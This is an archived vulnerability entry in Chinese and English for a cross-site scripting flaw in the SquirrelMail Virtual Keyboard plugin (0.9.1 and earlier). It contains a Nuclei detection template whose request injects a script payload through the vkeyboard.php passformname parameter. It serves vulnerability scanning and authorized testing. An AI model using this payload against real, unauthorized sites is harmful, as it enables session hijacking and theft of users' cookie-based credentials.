---
title: 'squirrelmail-vkeyboard-xss: SquirrelMail Virtual Keyboard <=0.9.1 - Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: ''
product: SquirrelMail Virtual Keyboard
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/squirrelmail/squirrelmail-vkeyboard-xss.yaml
biupoc_url: https://poc.biu.life/ti/v0VNVKY3w2Nmab9r4vxdneERB8Aot2ikR16I4oIuV0UaoZYVzmS17bo8YMA229z6a8HUb-9sI4qsIXroCwzSPlZ7gRvihKCm6Qxf7Bx-bCb4tg2Y9_DgPeGu9olBriffYhAz_Q
references:
- https://www.exploit-db.com/exploits/34814
- https://www.squirrelmail.org/plugin_view.php?id=159
- https://seclists.org/fulldisclosure/2010/Oct/236
- https://github.com/projectdiscovery/nuclei-templates/issues/7628
- https://www.squirrelmail.org/security/
---

# squirrelmail-vkeyboard-xss: SquirrelMail Virtual Keyboard <=0.9.1 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/v0VNVKY3w2Nmab9r4vxdneERB8Aot2ikR16I4oIuV0UaoZYVzmS17bo8YMA229z6a8HUb-9sI4qsIXroCwzSPlZ7gRvihKCm6Qxf7Bx-bCb4tg2Y9_DgPeGu9olBriffYhAz_Q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：SquirrelMail Virtual Keyboard
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

SquirrelMail Virtual Keyboard plugin 0.9.1 and prior contains a cross-site scripting vulnerability via the vkeyboard.php parameter. It fails to properly sanitize user-supplied input, which allows an attacker to execute arbitrary script in the browser of an unsuspecting user in the context of the affected site. This can allow the attacker to steal cookie-based authentication credentials and launch other attacks.

## PoC

```yaml
id: squirrelmail-vkeyboard-xss

info:
  name: SquirrelMail Virtual Keyboard <=0.9.1 - Cross-Site Scripting
  author: dhiyaneshDk
  severity: medium
  description: SquirrelMail Virtual Keyboard plugin 0.9.1 and prior contains a cross-site scripting vulnerability via the vkeyboard.php parameter. It fails to properly sanitize user-supplied input, which allows an attacker to execute arbitrary script in the browser of an unsuspecting user in the context of the affected site. This can allow the attacker to steal cookie-based authentication credentials and launch other attacks.
  reference:
    - https://www.exploit-db.com/exploits/34814
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:L/UI:R/S:C/C:L/I:L/A:N
    cvss-score: 5.4
    cwe-id: CWE-80,CWE-83
  metadata:
    max-request: 1
  tags: xss,squirrelmail,plugin,edb,vuln
variables:
  payload: "\"><script>alert({{rand_int()}});</script><script>/*"

http:
  - method: GET
    path:
      - '{{BaseURL}}/plugins/vkeyboard/vkeyboard.php?passformname={{url_encode(payload)}}'

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200

      - type: word
        words:
          - 'onclick="window.opener.document.forms[0].{{payload}}'
        part: body

      - type: word
        words:
          - "text/html"
        part: header
# digest: 4a0a00473045022100cc7300327728cce2b730c647047d4f15fc53b237dce9829a2d0ffc7e3b9332a6022011747c80036c533794d678b97f426d6b8f69d88d5d4e1429a7fe9db1d5e26762:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_squirrelmail-vkeyboard-xss-squirrelmail-virtual-keyboard-0-9-1-cross-site-scripting.yaml`](../../pocs/2025/2025_squirrelmail-vkeyboard-xss-squirrelmail-virtual-keyboard-0-9-1-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/squirrelmail/squirrelmail-vkeyboard-xss.yaml
- https://www.exploit-db.com/exploits/34814
- https://www.squirrelmail.org/plugin_view.php?id=159
- https://seclists.org/fulldisclosure/2010/Oct/236
- https://github.com/projectdiscovery/nuclei-templates/issues/7628
- https://www.squirrelmail.org/security/
